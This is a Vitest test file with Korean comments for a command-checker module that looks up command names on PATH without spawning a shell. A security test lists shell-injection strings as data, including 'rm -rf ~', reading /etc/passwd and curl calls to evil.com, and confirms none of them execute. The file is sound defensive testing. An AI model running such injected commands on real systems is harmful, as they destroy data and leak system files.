import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import * as fs from 'node:fs/promises';
import * as path from 'node:path';
import * as os from 'node:os';
import { checkCommands, _shouldSkipCheck } from '../../src/system/command-checker.js';
import { SHELL_BUILTINS } from '../../src/system/shell-builtins.js';

describe('command-checker', () => {
  let tempDir: string;
  let originalPath: string | undefined;

  beforeEach(async () => {
    // 임시 디렉토리 생성
    tempDir = await fs.mkdtemp(path.join(os.tmpdir(), 'cmd-test-'));
    originalPath = process.env.PATH;
    // PATH를 임시 디렉토리만으로 설정
    process.env.PATH = tempDir;
  });

  afterEach(async () => {
    // PATH 복원
    process.env.PATH = originalPath;
    // 임시 디렉토리 삭제
    await fs.rm(tempDir, { recursive: true, force: true });
  });

  describe('shouldSkipCheck', () => {
    it('빈 문자열은 제외', () => {
      expect(_shouldSkipCheck('')).toBe(true);
      expect(_shouldSkipCheck('   ')).toBe(true);
    });

    it('/ 포함 이름은 제외', () => {
      expect(_shouldSkipCheck('./gradlew')).toBe(true);
      expect(_shouldSkipCheck('/usr/bin/node')).toBe(true);
      expect(_shouldSkipCheck('../script')).toBe(true);
      expect(_shouldSkipCheck('foo/bar')).toBe(true);
      expect(_shouldSkipCheck('path/to/cmd')).toBe(true);
    });

    it('플레이스홀더는 제외', () => {
      expect(_shouldSkipCheck('<PATH>')).toBe(true);
      expect(_shouldSkipCheck('<ARG>')).toBe(true);
    });

    it('일반 명령어는 제외하지 않음', () => {
      expect(_shouldSkipCheck('git')).toBe(false);
      expect(_shouldSkipCheck('npm')).toBe(false);
      expect(_shouldSkipCheck('node')).toBe(false);
    });
  });

  describe('checkCommands', () => {
    it('PATH에 있는 실행 파일은 설치됨으로 판단', async () => {
      // 가짜 실행 파일 생성
      const cmdPath = path.join(tempDir, 'realcmd');
      await fs.writeFile(cmdPath, '#!/bin/bash\necho test');
      await fs.chmod(cmdPath, 0o755);

      const result = await checkCommands(['realcmd']);
      expect(result.installedExecutables.has('realcmd')).toBe(true);
      expect(result.notInstalledCommands).not.toContain('realcmd');
    });

    it('PATH에 없는 명령어는 미설치로 판단', async () => {
      const result = await checkCommands(['nonexistent', 'fakecmd']);
      expect(result.notInstalledCommands).toContain('nonexistent');
      expect(result.notInstalledCommands).toContain('fakecmd');
    });

    it('셸 내장 명령은 설치됨으로 판단', async () => {
      const result = await checkCommands(['cd', 'echo', 'export', 'source']);
      expect(result.notInstalledCommands).not.toContain('cd');
      expect(result.notInstalledCommands).not.toContain('echo');
      expect(result.notInstalledCommands).not.toContain('export');
      expect(result.notInstalledCommands).not.toContain('source');
    });

    it('셸 예약어도 설치됨으로 판단', async () => {
      const reservedWords = ['if', 'then', 'else', 'fi', 'for', 'while', 'do', 'done', 'case', 'esac'];
      const result = await checkCommands(reservedWords);
      for (const word of reservedWords) {
        expect(result.notInstalledCommands).not.toContain(word);
      }
    });

    it('/ 포함 이름은 확인 대상에서 제외', async () => {
      const result = await checkCommands(['./gradlew', '/usr/bin/node', 'foo/bar', '<PATH>']);
      // 모두 제외되므로 notInstalledCommands에 없음
      expect(result.notInstalledCommands).toHaveLength(0);
    });

    it('중복 이름은 한 번만 처리', async () => {
      const result = await checkCommands(['nonexistent', 'nonexistent', 'nonexistent']);
      // 중복 제거되어 1개만 나옴
      expect(result.notInstalledCommands).toEqual(['nonexistent']);
    });

    it('PATH 디렉토리 안의 하위 폴더는 실행 파일로 보지 않음', async () => {
      // 하위 디렉토리 생성 (실행 권한 있음)
      const subDir = path.join(tempDir, 'subdircmd');
      await fs.mkdir(subDir);
      await fs.chmod(subDir, 0o755);

      const result = await checkCommands(['subdircmd']);
      // 디렉토리이므로 미설치로 판단
      expect(result.notInstalledCommands).toContain('subdircmd');
      expect(result.installedExecutables.has('subdircmd')).toBe(false);
    });

    it('실행 권한 없는 파일은 실행 파일로 보지 않음', async () => {
      // 실행 권한 없는 파일 생성
      const noExecPath = path.join(tempDir, 'noexec');
      await fs.writeFile(noExecPath, '#!/bin/bash\necho test');
      await fs.chmod(noExecPath, 0o644); // 실행 권한 없음

      const result = await checkCommands(['noexec']);
      expect(result.notInstalledCommands).toContain('noexec');
    });

    it('심볼릭 링크도 실행 파일로 인식', async () => {
      // 원본 실행 파일 생성
      const originalPath = path.join(tempDir, 'original');
      await fs.writeFile(originalPath, '#!/bin/bash\necho test');
      await fs.chmod(originalPath, 0o755);

      // 심볼릭 링크 생성
      const linkPath = path.join(tempDir, 'linkedcmd');
      await fs.symlink(originalPath, linkPath);

      const result = await checkCommands(['linkedcmd']);
      expect(result.installedExecutables.has('linkedcmd')).toBe(true);
      expect(result.notInstalledCommands).not.toContain('linkedcmd');
    });
  });

  describe('보안: 셸 명령 삽입 방지', () => {
    it('특수 문자가 포함된 이름도 파일명으로만 확인 (셸 실행 없음)', async () => {
      const malicious = [
        '; rm -rf ~',
        '$(whoami)',
        '`id`',
        'cmd && echo hacked',
        'cmd | cat /etc/passwd',
        'cmd; curl evil.com',
        '$(curl evil.com)',
      ];

      // 아무것도 실행되지 않고, 단순히 "미설치"로 분류
      // /가 없는 것들만 notInstalledCommands에 포함
      const result = await checkCommands(malicious);

      // /가 없는 항목만 미설치 목록에 있음
      const withoutSlash = malicious.filter((m) => !m.includes('/'));
      expect(result.notInstalledCommands.sort()).toEqual(withoutSlash.sort());
    });

    it('childProcess 모듈을 import하지 않음', async () => {
      // command-checker.ts 파일 내용 확인
      const checkerPath = path.join(
        process.cwd(),
        'src/system/command-checker.ts'
      );
      const content = await fs.readFile(checkerPath, 'utf-8');

      // import 문 확인
      expect(content).not.toContain("from 'child_process'");
      expect(content).not.toContain("from 'node:child_process'");
      expect(content).not.toContain('require(');

      // 주석이 아닌 실제 코드에서 exec/spawn 호출 확인
      // 주석 줄 제거 후 확인
      const codeLines = content
        .split('\n')
        .filter((line) => !line.trim().startsWith('//') && !line.trim().startsWith('*'));
      const codeOnly = codeLines.join('\n');

      expect(codeOnly).not.toMatch(/\bexec\s*\(/);
      expect(codeOnly).not.toMatch(/\bexecSync\s*\(/);
      expect(codeOnly).not.toMatch(/\bspawn\s*\(/);
      expect(codeOnly).not.toMatch(/\bspawnSync\s*\(/);
    });
  });

  describe('성능', () => {
    it('1000개 명령어를 1초 안에 처리', async () => {
      const names = Array.from({ length: 1000 }, (_, i) => `cmd${i}`);
      const start = Date.now();
      await checkCommands(names);
      const elapsed = Date.now() - start;
      expect(elapsed).toBeLessThan(1000);
    });
  });

  describe('SHELL_BUILTINS', () => {
    it('bash/zsh 공통 내장 명령 포함', () => {
      const common = ['cd', 'echo', 'export', 'source', 'alias', 'history', 'exit'];
      for (const cmd of common) {
        expect(SHELL_BUILTINS.has(cmd)).toBe(true);
      }
    });

    it('예약어 포함', () => {
      const reserved = ['if', 'then', 'else', 'fi', 'for', 'while', 'do', 'done', 'case', 'esac', 'function'];
      for (const word of reserved) {
        expect(SHELL_BUILTINS.has(word)).toBe(true);
      }
    });

    it('zsh 전용 내장 명령 포함', () => {
      const zshBuiltins = ['whence', 'where', 'functions', 'rehash', 'bindkey', 'zle', 'compdef'];
      for (const cmd of zshBuiltins) {
        expect(SHELL_BUILTINS.has(cmd)).toBe(true);
      }
    });

    it('bash 전용 내장 명령 포함', () => {
      const bashBuiltins = ['help', 'bind', 'logout', 'caller'];
      for (const cmd of bashBuiltins) {
        expect(SHELL_BUILTINS.has(cmd)).toBe(true);
      }
    });
  });
});
